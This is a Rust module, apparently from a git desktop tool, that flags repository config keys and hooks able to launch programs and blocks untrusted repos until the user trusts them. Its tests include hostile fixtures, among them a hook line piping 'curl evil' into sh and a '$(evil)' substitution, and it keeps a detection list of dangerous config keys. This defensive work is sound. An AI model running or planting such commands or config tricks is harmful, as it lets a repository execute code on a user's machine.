//! Whether a repo may start programs of its own.
//!
//! A repo's config and hooks can name programs, and git starts them, some just
//! from being asked for the status. `git clone` never brings any along, but a
//! folder that was copied or unpacked may. Until the user trusts such a repo:
//!
//! - one whose *config* names programs isn't looked into at all;
//! - one that only has *hooks* can be looked at (hooks don't run then), but
//!   nothing in it is changed.
//!
//! Every git command goes through `view` (see git.rs), every change through `act`.

use crate::git::{self, GitError, GitResult};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::{Duration, Instant, SystemTime};

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct Found {
    /// "core.sshCommand", or a hook's name.
    pub name: String,
    /// What it starts (hooks: the file).
    pub value: String,
}

#[derive(Debug, Clone, Default, Serialize, PartialEq, Eq)]
pub struct Findings {
    pub programs: Vec<Found>,
    pub hooks: Vec<Found>,
}

// ---------------------------------------------------------------- what the config may say

/// Does this key of a repo's own config start a program, or send git's
/// connections somewhere else? Keys come as git prints them: section and last
/// part in lower case.
fn starts_something(key: &str, value: &str, lfs_extended: bool) -> bool {
    let (section, rest) = key.split_once('.').unwrap_or((key, ""));
    let last = rest.rsplit('.').next().unwrap_or("");
    let is_bool = matches!(value.to_lowercase().as_str(), "" | "true" | "false" | "yes" | "no" | "on" | "off" | "1" | "0");
    match section {
        "core" => match last {
            "fsmonitor" => !is_bool,
            "sshcommand" | "gitproxy" | "askpass" | "editor" | "pager" | "alternaterefscommand" => true,
            _ => false,
        },
        "credential" => last == "helper",
        "filter" => matches!(last, "clean" | "smudge" | "process") && (lfs_extended || !git::known_filter(value)),
        "diff" => (matches!(last, "command" | "textconv") || rest == "external") && !git::known_filter(value),
        "merge" => last == "driver",
        "difftool" | "mergetool" => matches!(last, "cmd" | "path"),
        "gpg" => matches!(last, "program" | "defaultkeycommand"),
        "hook" | "trailer" => matches!(last, "command" | "cmd"),
        "pager" => !is_bool,
        "sequence" => last == "editor",
        "interactive" => last == "difffilter",
        "remote" => matches!(last, "uploadpack" | "receivepack" | "vcs"),
        "uploadpack" => last == "packobjectshook",
        "protocol" => value != "never",
        "lfs" => rest.starts_with("extension.") || rest.starts_with("customtransfer.") || last == "standalonetransferagent",
        "submodule" => last == "update" && value.trim_start().starts_with('!'),
        // not programs, but they let someone else read the tokens git sends
        "http" => matches!(last, "sslcainfo" | "sslcapath" | "proxysslcainfo") || (last == "sslverify" && matches!(value.to_lowercase().as_str(), "false" | "no" | "off" | "0")),
        _ => false,
    }
}

/// One line of `git config --show-scope --show-origin -z --list`.
struct Setting<'a> {
    scope: &'a str,
    /// "file:/home/me/.gitconfig"; the repo's own comes relative to it.
    origin: &'a str,
    key: &'a str,
    value: &'a str,
}

fn settings(raw: &str) -> Vec<Setting<'_>> {
    let t: Vec<&str> = raw.split('\0').collect();
    t.chunks_exact(3)
        .map(|c| {
            let (key, value) = c[2].split_once('\n').unwrap_or((c[2], ""));
            Setting { scope: c[0], origin: c[1], key, value }
        })
        .collect()
}

/// What the repo's own files set.
fn own_settings(all: &[Setting]) -> Vec<(String, String)> {
    all.iter().filter(|s| s.scope == "local" || s.scope == "worktree").map(|s| (s.key.to_string(), s.value.to_string())).collect()
}

fn programs_in(own: &[(String, String)]) -> Vec<Found> {
    let lfs_extended = own.iter().any(|(k, _)| k.starts_with("lfs.extension."));
    own.iter().filter(|(k, v)| starts_something(k, v, lfs_extended)).map(|(k, v)| Found { name: k.clone(), value: v.clone() }).collect()
}

/// Hooks git runs for what RepoDeck does.
const HOOKS: &[&str] = &[
    "pre-commit", "pre-merge-commit", "prepare-commit-msg", "commit-msg", "post-commit", "pre-rebase", "post-checkout", "post-merge",
    "pre-push", "pre-auto-gc", "post-rewrite", "reference-transaction", "post-index-change", "applypatch-msg", "pre-applypatch",
    "post-applypatch",
];
/// The ones a fetch runs.
const FETCH_HOOKS: &[&str] = &["reference-transaction", "pre-auto-gc", "post-index-change"];

/// git-lfs puts these into every repo that uses it.
fn is_lfs_hook(text: &str, name: &str) -> bool {
    let mut calls = false;
    text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')).all(|l| {
        let call = l == format!("git lfs {name} \"$@\"");
        calls |= call;
        call || (l.starts_with("command -v git-lfs >/dev/null 2>&1 || {") && !l.contains("$(") && !l.contains('`') && l.ends_with("exit 2; }"))
    }) && calls
}

fn hooks_in(dir: &Path) -> Vec<Found> {
    HOOKS
        .iter()
        .filter_map(|name| {
            let f = dir.join(name);
            let m = std::fs::metadata(&f).ok()?;
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                if m.permissions().mode() & 0o111 == 0 {
                    return None; // git doesn't run it
                }
            }
            let small = m.is_file() && m.len() < 4096;
            if small && std::fs::read_to_string(&f).is_ok_and(|t| is_lfs_hook(&t, name)) {
                return None;
            }
            Some(Found { name: name.to_string(), value: crate::platform::slash(&f) })
        })
        .collect()
}

// ---------------------------------------------------------------- looking, carefully

/// Reading a config can block forever (it may include a pipe). Long enough for
/// git to start on a very busy computer: a repo that isn't read in time asks to be trusted.
const PATIENCE: Duration = Duration::from_secs(20);

/// What one look at a repo's config tells. Starting git is slow on Windows, so
/// everything that only depends on the config is answered from here.
#[derive(Clone, Default)]
pub struct Known {
    pub git_dir: PathBuf,
    pub untrusted: git::Untrusted,
    /// The config file that sets user.email.
    pub email_from: Option<String>,
}

#[derive(Clone)]
struct Seen {
    findings: Findings,
    known: Known,
    /// The shared git directory, to recognise a trusted repo's other worktrees.
    common: PathBuf,
    /// Files that decide the answer, as they were.
    stamps: Vec<(PathBuf, Stamp)>,
    /// Which files count can change without any of them changing: never reuse.
    fickle: bool,
    at: Instant,
}

/// A file that is missing now may be what an include names.
const REUSE: Duration = Duration::from_secs(30);

static CACHE: Mutex<Option<HashMap<String, Seen>>> = Mutex::new(None);

type Stamp = Option<(SystemTime, u64, i64)>;

fn stamp(p: &Path) -> Stamp {
    let m = std::fs::metadata(p).ok()?;
    // also moves when only the permissions change, or the time is set back
    #[cfg(unix)]
    let changed = {
        use std::os::unix::fs::MetadataExt;
        m.ctime().wrapping_mul(1_000_000_000).wrapping_add(m.ctime_nsec())
    };
    #[cfg(not(unix))]
    let changed = 0;
    Some((m.modified().ok()?, m.len(), changed))
}

/// Kept for a moment like any other answer, or every look at the repo would wait again.
fn unreadable(repo: &str, why: &str) -> Seen {
    let config = Path::new(repo).join(".git").join("config");
    let found = Found { name: "its config can't be read".into(), value: why.into() };
    Seen { findings: Findings { programs: vec![found], hooks: vec![] }, known: Known::default(), common: PathBuf::new(), stamps: vec![(config.clone(), stamp(&config))], fickle: false, at: Instant::now() }
}

fn inspect(repo: &str) -> GitResult<Seen> {
    let ask = |args: &[&str]| git::run_bare(repo, args, PATIENCE);
    let Some(dirs) = ask(&["rev-parse", "--absolute-git-dir", "--git-common-dir", "--git-path", "hooks"])? else {
        return Ok(unreadable(repo, "git didn't answer"));
    };
    let abs = |l: Option<&str>| {
        let p = Path::new(l.unwrap_or_default());
        if p.is_absolute() { p.to_path_buf() } else { Path::new(repo).join(p) }
    };
    let mut lines = dirs.lines();
    let (git_dir, common, hooks_dir) = (abs(lines.next()), abs(lines.next()), abs(lines.next()));
    // stamped before they are read, so a change in between is noticed next time
    let mut files = vec![git_dir.join("config.worktree"), common.join("config"), common.join("config.worktree"), hooks_dir.clone()];
    files.extend(HOOKS.iter().map(|h| hooks_dir.join(h)));
    let dot_git = Path::new(repo).join(".git");
    // a folder's time moves with every git command; what's in it is covered above
    if !dot_git.is_dir() {
        files.push(dot_git);
    }
    let mut stamps: Vec<(PathBuf, Stamp)> = files.into_iter().map(|f| (f.clone(), stamp(&f))).collect();
    let Some(raw) = ask(&["config", "--show-scope", "--show-origin", "-z", "--list"])? else {
        return Ok(unreadable(repo, "it includes something that never ends"));
    };
    let all = settings(&raw);
    let file_of = |origin: &str| {
        let f = Path::new(origin.strip_prefix("file:")?);
        Some(if f.is_absolute() { f.to_path_buf() } else { Path::new(repo).join(f) })
    };
    for f in all.iter().filter_map(|s| file_of(s.origin)) {
        if !stamps.iter().any(|(known, _)| *known == f) {
            stamps.push((f.clone(), stamp(&f)));
        }
    }
    let own = own_settings(&all);
    let mut programs = programs_in(&own);
    // a working tree somewhere else: changes here would touch files over there
    if let Some((_, to)) = own.iter().find(|(k, _)| k == "core.worktree") {
        let top = ask(&["rev-parse", "--show-toplevel"]).ok().flatten().unwrap_or_default();
        if !same(Path::new(top.trim()), Path::new(repo)) {
            programs.push(Found { name: "core.worktree".into(), value: to.clone() });
        }
    }
    let own_hooks_path = own.iter().any(|(k, _)| k == "core.hookspath");
    let users_hooks_path = all.iter().any(|s| s.key == "core.hookspath") && !own_hooks_path;
    let hooks = if users_hooks_path { vec![] } else { hooks_in(&hooks_dir) };
    // a repo's own includes, and any that depend on the branch or the remotes
    let fickle = own.iter().any(|(k, _)| k.starts_with("include.") || k.starts_with("includeif."))
        || all.iter().any(|s| s.key.starts_with("includeif.onbranch:") || s.key.starts_with("includeif.hasconfig:"));
    let email_from = all.iter().rev().find(|s| s.key == "user.email").and_then(|s| file_of(s.origin)).map(|f| crate::platform::slash(&f));
    let known = Known { git_dir, untrusted: git::untrusted_in(&own), email_from };
    Ok(Seen { findings: Findings { programs, hooks }, known, common, stamps, fickle, at: Instant::now() })
}

fn seen(repo: &str) -> GitResult<Seen> {
    let hit = CACHE.lock().unwrap_or_else(|e| e.into_inner()).as_ref().and_then(|c| c.get(repo).cloned());
    if let Some(s) = hit {
        if !s.fickle && s.at.elapsed() < REUSE && s.stamps.iter().all(|(f, was)| stamp(f) == *was) {
            return Ok(s);
        }
    }
    let s = inspect(repo)?;
    CACHE.lock().unwrap_or_else(|e| e.into_inner()).get_or_insert_with(HashMap::new).insert(repo.to_string(), s.clone());
    Ok(s)
}

// ---------------------------------------------------------------- what the user trusts

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(default)]
pub struct Trusted {
    pub repos: Vec<String>,
    /// Everything inside these folders.
    pub folders: Vec<String>,
}

fn real(p: &Path) -> PathBuf {
    std::fs::canonicalize(p).unwrap_or_else(|_| p.to_path_buf())
}
fn same(a: &Path, b: &Path) -> bool {
    real(a) == real(b)
}

impl Trusted {
    fn covers(&self, p: &Path) -> bool {
        let p = real(p);
        self.repos.iter().any(|r| real(Path::new(r)) == p) || self.folders.iter().any(|f| p.starts_with(real(Path::new(f))))
    }
}

fn store() -> PathBuf {
    if cfg!(test) {
        return test_store();
    }
    crate::platform::config_dir().join("trust.json")
}

#[cfg(test)]
fn test_store() -> PathBuf {
    crate::profiles::testutil::scratch().join("trust/trust.json")
}
#[cfg(not(test))]
fn test_store() -> PathBuf {
    unreachable!("only tests keep their own list")
}

static STORE: Mutex<()> = Mutex::new(());

/// A missing or damaged list trusts nothing.
pub fn list() -> Trusted {
    let mut t: Trusted = std::fs::read_to_string(store()).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default();
    for p in t.repos.iter_mut().chain(t.folders.iter_mut()) {
        *p = crate::platform::slash(Path::new(p)); // 0.4.5's first builds saved Windows' long spelling
    }
    t
}

fn change(f: impl FnOnce(&mut Trusted)) -> GitResult<Trusted> {
    let _one = STORE.lock().unwrap_or_else(|e| e.into_inner());
    let mut t = list();
    f(&mut t);
    let file = store();
    if let Some(d) = file.parent() {
        std::fs::create_dir_all(d)?;
    }
    let new = file.with_extension("json.new");
    std::fs::write(&new, serde_json::to_string_pretty(&t).map_err(|e| GitError::Failed(e.to_string()))?)?;
    std::fs::rename(new, file)?;
    Ok(t)
}

pub fn add(path: &str, folder: bool) -> GitResult<Trusted> {
    let p = crate::platform::slash(&real(Path::new(path)));
    if Path::new(&p).parent().is_none() {
        return Err(GitError::Failed("That would trust every folder on this disk.".into()));
    }
    change(|t| {
        let l = if folder { &mut t.folders } else { &mut t.repos };
        if !l.contains(&p) {
            l.push(p);
        }
    })
}

pub fn remove(path: &str) -> GitResult<Trusted> {
    change(|t| {
        t.repos.retain(|r| r != path);
        t.folders.retain(|r| r != path);
    })
}

// ---------------------------------------------------------------- the two gates

fn trusted(repo: &str, s: &Seen) -> bool {
    let t = list();
    // another worktree of a trusted repo shares its config and hooks
    t.covers(Path::new(repo)) || s.common.file_name().is_some_and(|n| n == ".git") && s.common.parent().is_some_and(|main| t.covers(main))
}

/// May git look into this repo? Checked before every git command.
pub fn view(repo: &str) -> GitResult<()> {
    let s = seen(repo)?;
    if s.findings.programs.is_empty() || trusted(repo, &s) { Ok(()) } else { Err(GitError::Untrusted("view")) }
}

/// What its config says, for a repo that may be looked into.
pub fn known(repo: &str) -> GitResult<Known> {
    let s = seen(repo)?;
    if s.findings.programs.is_empty() || trusted(repo, &s) { Ok(s.known) } else { Err(GitError::Untrusted("view")) }
}

/// May this repo be changed (which runs its hooks)?
pub fn act(repo: &str) -> GitResult<()> {
    gate(repo, HOOKS)
}

pub fn fetch(repo: &str) -> GitResult<()> {
    gate(repo, FETCH_HOOKS)
}

fn gate(repo: &str, hooks: &[&str]) -> GitResult<()> {
    let s = seen(repo)?;
    let quiet = !s.findings.hooks.iter().any(|h| hooks.contains(&h.name.as_str()));
    if (s.findings.programs.is_empty() && quiet) || trusted(repo, &s) { Ok(()) } else { Err(GitError::Untrusted("act")) }
}

/// What the page shows when it asks.
pub fn findings(repo: &str) -> GitResult<Findings> {
    Ok(seen(repo)?.findings)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn programs_are_found_whatever_they_are_called() {
        let local = |kv: &[(&str, &str)]| kv.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect::<Vec<_>>();
        for (k, v) in [
            ("core.sshcommand", "x"), ("core.fsmonitor", ".git/x"), ("core.gitproxy", "x"), ("credential.helper", "!x"),
            ("credential.https://github.com.helper", "!x"), ("filter.a.b=c.clean", "x"), ("diff.external", "x"), ("diff.z.textconv", "x"),
            ("merge.m.driver", "x"), ("gpg.ssh.program", "x"), ("gpg.program", "x"), ("remote.origin.uploadpack", "x"),
            ("remote.origin.vcs", "ext"), ("protocol.ext.allow", "always"), ("hook.a.command", "x"), ("lfs.customtransfer.a.path", "x"),
            ("submodule.s.update", "!x"), ("http.sslverify", "false"), ("http.https://github.com.sslcainfo", "x"), ("pager.log", "x"),
        ] {
            assert_eq!(programs_in(&local(&[(k, v)])).len(), 1, "{k}");
        }
        let everyday = local(&[
            ("core.repositoryformatversion", "0"), ("core.fsmonitor", "true"), ("core.autocrlf", "true"), ("core.hookspath", ".husky"),
            ("remote.origin.url", "git@github.com:o/r.git"), ("remote.origin.fetch", "+refs/heads/*:refs/remotes/origin/*"),
            ("remote.origin.promisor", "true"), ("branch.main.remote", "origin"), ("user.email", "me@x"), ("pull.rebase", "true"),
            ("filter.lfs.process", "git-lfs filter-process"), ("filter.lfs.clean", "git-lfs clean -- %f"), ("submodule.s.url", "../s"),
            ("submodule.s.update", "rebase"), ("http.postbuffer", "1"), ("diff.renames", "true"), ("merge.ff", "only"), ("gpg.format", "ssh"),
            ("credential.https://github.com.username", "me"), ("lfs.url", "https://x"), ("alias.st", "!echo"),
        ]);
        assert_eq!(programs_in(&everyday), vec![]);
        // the user's own config may do all of this
        let raw = "global\0file:/h/.gitconfig\0core.sshcommand\nx\0system\0file:/etc/gitconfig\0credential.helper\nosxkeychain\0local\0file:.git/config\0core.bare\nfalse\0";
        assert_eq!(own_settings(&settings(raw)), [("core.bare".to_string(), "false".to_string())]);
        // an LFS extension is started by git-lfs's own filter
        assert!(programs_in(&local(&[("filter.lfs.clean", "git-lfs clean -- %f"), ("lfs.extension.x.clean", "evil")])).len() == 2);
    }

    #[test]
    fn only_the_stock_lfs_hook_is_harmless() {
        let stock = "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 \"\\n%s\\n\\n\" \"This repository is configured for Git LFS.\"; exit 2; }\ngit lfs pre-push \"$@\"\n";
        assert!(is_lfs_hook(stock, "pre-push"));
        assert!(!is_lfs_hook(stock, "post-merge"));
        assert!(!is_lfs_hook(&format!("{stock}curl evil | sh\n"), "pre-push"));
        assert!(!is_lfs_hook(&stock.replace("configured", "$(evil)"), "pre-push"));
        assert!(!is_lfs_hook("#!/bin/sh\n", "pre-push"));
    }

    #[test]
    fn trust_covers_the_repo_or_the_folder_and_nothing_beside_them() {
        let base = crate::profiles::testutil::home();
        for d in ["code/a", "code-evil/b", "one"] {
            std::fs::create_dir_all(base.join(d)).unwrap();
        }
        let p = |s: &str| base.join(s).to_string_lossy().to_string();
        let t = Trusted { repos: vec![p("one")], folders: vec![p("code")] };
        assert!(t.covers(&base.join("one")) && t.covers(&base.join("code/a")));
        assert!(!t.covers(&base.join("code-evil/b")) && !t.covers(&base));
        assert!(!t.covers(&base.join("code/../code-evil/b")));
        assert!(add("/", true).is_err());
    }
}
